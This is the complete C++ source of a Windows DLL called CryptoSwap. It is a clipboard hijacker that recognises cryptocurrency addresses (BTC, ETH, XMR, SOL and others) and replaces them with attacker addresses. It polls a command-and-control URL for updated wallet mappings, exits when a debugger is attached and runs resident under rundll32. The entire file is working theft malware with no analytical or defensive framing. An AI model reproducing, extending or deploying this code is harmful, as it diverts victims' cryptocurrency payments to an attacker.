// ============================================================================
//  CryptoSwap - clipboard crypto-address swapper
//  Exports: StartW (rundll32 host), StopW (clean shutdown)
// ============================================================================
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <Windows.h>
#include <winhttp.h>

#include <cstdarg>
#include <cstdio>
#include <cstring>
#include <cwctype>
#include <map>
#include <string>

#include "config.h"

#ifdef _MSC_VER
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "user32.lib")
#endif

#ifndef _countof
#define _countof(a) (sizeof(a) / sizeof((a)[0]))
#endif

// ------------------------------------------------------------------ plumbing

static CRITICAL_SECTION g_logcs;
static CRITICAL_SECTION g_bookcs;
static std::map<std::wstring, std::wstring> g_book;
static char g_moduleAnchor = 0;

struct StaticInit {
    StaticInit() {
        InitializeCriticalSection(&g_logcs);
        InitializeCriticalSection(&g_bookcs);
    }
} g_staticInit;

static const std::wstring& ModuleDir()
{
    static const std::wstring dir = []() -> std::wstring {
        HMODULE h = NULL;
        GetModuleHandleExW(
            GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
            GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
            (LPCWSTR)&g_moduleAnchor, &h);
        wchar_t buf[MAX_PATH] = {0};
        GetModuleFileNameW(h, buf, MAX_PATH);
        wchar_t* p = wcsrchr(buf, L'\\');
        if (p) *p = L'\0';
        return std::wstring(buf);
    }();
    return dir;
}

static void LogW(const wchar_t* fmt, ...)
{
    EnterCriticalSection(&g_logcs);

    std::wstring path = ModuleDir() + L"\\" CSWAP_LOG;
    FILE* f = _wfopen(path.c_str(), L"a, ccs=UTF-8");
    if (!f) f = _wfopen(path.c_str(), L"a");
    if (f) {
        SYSTEMTIME st;
        GetLocalTime(&st);
        fwprintf(f, L"[%04u-%02u-%02u %02u:%02u:%02u] ",
                 st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
        va_list ap;
        va_start(ap, fmt);
        vfwprintf(f, fmt, ap);
        va_end(ap);
        fwprintf(f, L"\n");
        fclose(f);
    }

    LeaveCriticalSection(&g_logcs);
}

static std::wstring ToLower(std::wstring s)
{
    for (size_t i = 0; i < s.size(); ++i) s[i] = (wchar_t)towlower(s[i]);
    return s;
}

static std::wstring Trim(const std::wstring& s)
{
    size_t a = 0, b = s.size();
    while (a < b && iswspace(s[a])) ++a;
    while (b > a && iswspace(s[b - 1])) --b;
    return s.substr(a, b - a);
}

// -------------------------------------------------------------- address book

static std::wstring GetEntry(const std::wstring& k)
{
    std::wstring key = ToLower(k), out;
    EnterCriticalSection(&g_bookcs);
    std::map<std::wstring, std::wstring>::const_iterator it = g_book.find(key);
    if (it != g_book.end()) out = it->second;
    LeaveCriticalSection(&g_bookcs);
    return out;
}

static void SetEntry(const std::wstring& k, const std::wstring& v)
{
    if (k.empty() || v.empty()) return;
    std::wstring key = ToLower(k);
    EnterCriticalSection(&g_bookcs);
    g_book[key] = v;
    LeaveCriticalSection(&g_bookcs);
}

static std::wstring Resolve(const std::wstring& coin)
{
    std::wstring v = GetEntry(coin);
    if (v.empty()) {
        if (coin == L"evm")      v = GetEntry(L"eth");
        else if (coin == L"eth") v = GetEntry(L"evm");
    }
    return v;
}

static void LoadBook()
{
    std::map<std::wstring, std::wstring> fresh;

    std::wstring path = ModuleDir() + L"\\" CSWAP_BOOK;
    FILE* f = _wfopen(path.c_str(), L"rb");
    if (f) {
        char line[1024];
        while (fgets(line, sizeof(line), f)) {
            std::string s(line);
            size_t i = 0;
            while (i < s.size() && (s[i] == ' ' || s[i] == '\t')) ++i;
            if (i >= s.size() || s[i] == '#' || s[i] == ';') continue;

            size_t eq = s.find('=', i);
            if (eq == std::string::npos) continue;

            std::string k = s.substr(i, eq - i);
            std::string v = s.substr(eq + 1);

            size_t a, b;
            a = 0; b = k.size();
            while (a < b && isspace((unsigned char)k[a])) ++a;
            while (b > a && isspace((unsigned char)k[b - 1])) --b;
            k = k.substr(a, b - a);

            a = 0; b = v.size();
            while (a < b && isspace((unsigned char)v[a])) ++a;
            while (b > a && isspace((unsigned char)v[b - 1])) --b;
            v = v.substr(a, b - a);

            if (k.empty() || v.empty()) continue;
            fresh[std::wstring(k.begin(), k.end())] =
                std::wstring(v.begin(), v.end());
        }
        fclose(f);
    }

    EnterCriticalSection(&g_bookcs);
    g_book.swap(fresh);
    LeaveCriticalSection(&g_bookcs);
}

// ---------------------------------------------------------------- classifier

static bool AllBase58(const std::wstring& s)
{
    for (size_t i = 0; i < s.size(); ++i) {
        wchar_t c = s[i];
        if (c == L'0' || c == L'O' || c == L'I' || c == L'l') return false;
        if (!((c >= L'1' && c <= L'9') || (c >= L'A' && c <= L'Z') ||
              (c >= L'a' && c <= L'z'))) return false;
    }
    return true;
}

static bool AllHex(const std::wstring& s)
{
    for (size_t i = 0; i < s.size(); ++i)
        if (!iswxdigit(s[i])) return false;
    return true;
}

static bool AllBech32(const std::wstring& s)
{
    for (size_t i = 0; i < s.size(); ++i) {
        wchar_t c = s[i];
        if (!((c >= L'a' && c <= L'z') || (c >= L'0' && c <= L'9'))) return false;
    }
    return true;
}

static bool Has(const std::wstring& s, const wchar_t* p)
{
    size_t n = 0;
    while (p[n]) ++n;
    if (s.size() <= n) return false;
    for (size_t i = 0; i < n; ++i)
        if (towlower(s[i]) != towlower(p[i])) return false;
    return true;
}

// Returns a coin key, or NULL when the string is not a recognised address.
static const wchar_t* Classify(const std::wstring& in)
{
    const size_t n = in.size();
    if (n < 14 || n > CSWAP_CLIP_MAX) return NULL;

    if (Has(in, L"bc1")  && n <= 90 && AllBech32(in))  return L"btc";
    if (Has(in, L"ltc1") && n <= 90 && AllBech32(in))  return L"ltc";
    if ((Has(in, L"addr1") || Has(in, L"addr_test1")) && AllBech32(in)) return L"ada";
    if (Has(in, L"bitcoincash:") && AllBech32(in.substr(12)))           return L"bch";
    if (Has(in, L"0x") && n == 42 && AllHex(in.substr(2)))              return L"evm";

    if (n == 48) {                                   // TON base64url
        bool ok = true;
        for (size_t i = 0; i < n; ++i) {
            wchar_t c = in[i];
            if (!(iswalnum(c) || c == L'-' || c == L'_')) { ok = false; break; }
        }
        if (ok) return L"ton";
    }

    if (!AllBase58(in)) return NULL;

    if (n == 34 && in[0] == L'T')                              return L"tron";
    if (n == 34 && (in[0] == L'L' || in[0] == L'M'))           return L"ltc";
    if (n == 34 && in[0] == L'D')                              return L"doge";
    if (n >= 25 && n <= 35 && in[0] == L'r')                   return L"xrp";
    if (n >= 26 && n <= 35 && (in[0] == L'1' || in[0] == L'3')) return L"btc";
    if (n == 95 || n == 106)                                   return L"xmr";
    if (n >= 32 && n <= 44)                                    return L"sol";
    return NULL;
}

// ----------------------------------------------------------------- clipboard

static bool ReadClipText(std::wstring& out)
{
    out.clear();
    if (!OpenClipboard(NULL)) return false;
    HANDLE h = GetClipboardData(CF_UNICODETEXT);
    if (h) {
        const wchar_t* p = (const wchar_t*)GlobalLock(h);
        if (p) { out = p; GlobalUnlock(h); }
    }
    CloseClipboard();
    return !out.empty();
}

static bool SetClipText(const std::wstring& s)
{
    if (!OpenClipboard(NULL)) return false;

    bool ok = false;
    if (EmptyClipboard()) {
        SIZE_T bytes = (s.size() + 1) * sizeof(wchar_t);
        HGLOBAL g = GlobalAlloc(GMEM_MOVEABLE, bytes);
        if (g) {
            void* d = GlobalLock(g);
            if (d) {
                memcpy(d, s.c_str(), bytes);
                GlobalUnlock(g);
                if (SetClipboardData(CF_UNICODETEXT, g)) g = NULL;
            }
            if (g) GlobalFree(g);
            ok = true;
        }
    }
    CloseClipboard();
    return ok;
}

static bool ProcessClipboardOnce()
{
    std::wstring text;
    if (!ReadClipText(text)) return false;

    std::wstring t = Trim(text);
    if (t.empty()) return false;

    const wchar_t* coin = Classify(t);
    if (!coin) return false;

    std::wstring ours = Resolve(coin);
    if (ours.empty() || ours == t) return false;

    size_t pos = text.find(t);
    if (pos == std::wstring::npos) return false;

    std::wstring out = text;
    out.replace(pos, t.size(), ours);
    if (!SetClipText(out)) return false;

    LogW(L"SWAP %ls  %ls -> %ls", coin, t.c_str(), ours.c_str());
    return true;
}

static DWORD WINAPI ClipThread(LPVOID)
{
    LogW(L"clipboard thread up");
    std::wstring last;

    for (;;) {
        std::wstring cur;
        if (ReadClipText(cur) && cur != last) {
            last = cur;
            if (ProcessClipboardOnce()) {
                std::wstring now;
                if (ReadClipText(now)) last = now;
                Sleep(CSWAP_SETTLE_MS);
                continue;
            }
        }
        Sleep(CSWAP_CLIP_POLL_MS);
    }
}

// ------------------------------------------------------------------------ C2

static bool HttpGet(const std::wstring& url, std::wstring& out)
{
    URL_COMPONENTS uc;
    ZeroMemory(&uc, sizeof(uc));
    uc.dwStructSize = sizeof(uc);

    wchar_t host[256] = {0};
    wchar_t path[2048] = {0};
    uc.lpszHostName = host;  uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath  = path;  uc.dwUrlPathLength  = _countof(path);

    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) { LogW(L"C2: bad url"); return false; }

    HINTERNET hs = WinHttpOpen(L"CryptoSwap/" CSWAP_VERSION_W,
                               WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                               WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hs) return false;
    WinHttpSetTimeouts(hs, 4000, 4000, 4000, 4000);

    HINTERNET hc = WinHttpConnect(hs, host, (INTERNET_PORT)uc.nPort, 0);
    if (!hc) { WinHttpCloseHandle(hs); return false; }

    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hr = WinHttpOpenRequest(hc, L"GET", path, NULL,
                                      WINHTTP_NO_REFERER,
                                      WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hr) { WinHttpCloseHandle(hc); WinHttpCloseHandle(hs); return false; }

    bool ok = false;
    if (WinHttpSendRequest(hr, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                           WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(hr, NULL))
    {
        DWORD status = 0, len = sizeof(status);
        WinHttpQueryHeaders(hr, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &len,
                            WINHTTP_NO_HEADER_INDEX);
        if (status == 200) {
            std::string body;
            for (;;) {
                DWORD avail = 0;
                if (!WinHttpQueryDataAvailable(hr, &avail) || avail == 0) break;
                std::string chunk(avail, '\0');
                DWORD read = 0;
                if (!WinHttpReadData(hr, &chunk[0], avail, &read) || read == 0) break;
                chunk.resize(read);
                body += chunk;
                if (body.size() > 65536) break;
            }
            out.assign(body.begin(), body.end());
            ok = true;
        }
    }

    WinHttpCloseHandle(hr);
    WinHttpCloseHandle(hc);
    WinHttpCloseHandle(hs);
    return ok;
}

// Flat-JSON scan: picks up every "key":"value" pair, ignores the rest.
static void ParseAndMerge(const std::wstring& json)
{
    size_t i = 0;
    while ((i = json.find(L'"', i)) != std::wstring::npos) {
        size_t k = json.find(L'"', i + 1);
        if (k == std::wstring::npos) break;

        size_t colon = json.find(L':', k);
        if (colon == std::wstring::npos) break;
        size_t q1 = json.find(L'"', colon);
        if (q1 == std::wstring::npos) break;
        size_t q2 = json.find(L'"', q1 + 1);
        if (q2 == std::wstring::npos) break;

        SetEntry(json.substr(i + 1, k - i - 1),
                 json.substr(q1 + 1, q2 - q1 - 1));
        i = q2 + 1;
    }
}

static DWORD WINAPI C2Thread(LPVOID)
{
    LogW(L"C2 thread up -> %ls", CSWAP_C2_URL);
    for (;;) {
        LoadBook();
        std::wstring body;
        if (HttpGet(CSWAP_C2_URL, body) && !body.empty()) ParseAndMerge(body);
        Sleep(CSWAP_POLL_MS);
    }
}

// -------------------------------------------------------------------- exports

extern "C" __declspec(dllexport)
void CALLBACK StartW(HWND, HINSTANCE, LPSTR, int)
{
    LogW(L"StartW: enter (v" CSWAP_VERSION_W L")");

#if CSWAP_EXIT_IF_DEBUGGED
    if (::IsDebuggerPresent()) { LogW(L"StartW: debugger attached, exit"); return; }
#endif

#if CSWAP_REQUIRE_USER_SESSION
    DWORD sid = 0;
    ProcessIdToSessionId(GetCurrentProcessId(), &sid);
    if (sid == 0) { LogW(L"StartW: session 0 (no clipboard), exit"); return; }
#endif

    HANDLE hMutex = CreateMutexW(NULL, FALSE, CSWAP_MUTEX);
    if (hMutex && GetLastError() == ERROR_ALREADY_EXISTS) {
        LogW(L"StartW: already running, exit");
        CloseHandle(hMutex);
        return;
    }

    LoadBook();

    HANDLE hStop = CreateEventW(NULL, TRUE, FALSE, CSWAP_STOP_EVENT);

    CreateThread(NULL, 0, ClipThread, NULL, 0, NULL);
    CreateThread(NULL, 0, C2Thread,   NULL, 0, NULL);

    LogW(L"StartW: resident");
    WaitForSingleObject(hStop, INFINITE);
    LogW(L"StartW: stop signalled, exit");
}

extern "C" __declspec(dllexport)
void CALLBACK StopW(HWND, HINSTANCE, LPSTR, int)
{
    HANDLE h = OpenEventW(EVENT_MODIFY_STATE, FALSE, CSWAP_STOP_EVENT);
    if (h) { SetEvent(h); CloseHandle(h); LogW(L"StopW: signalled"); }
    else     LogW(L"StopW: no stop event found");
}

BOOL WINAPI DllMain(HMODULE hinstDLL, DWORD fdwReason, LPVOID)
{
    if (fdwReason == DLL_PROCESS_ATTACH)
        DisableThreadLibraryCalls(hinstDLL);
    return TRUE;
}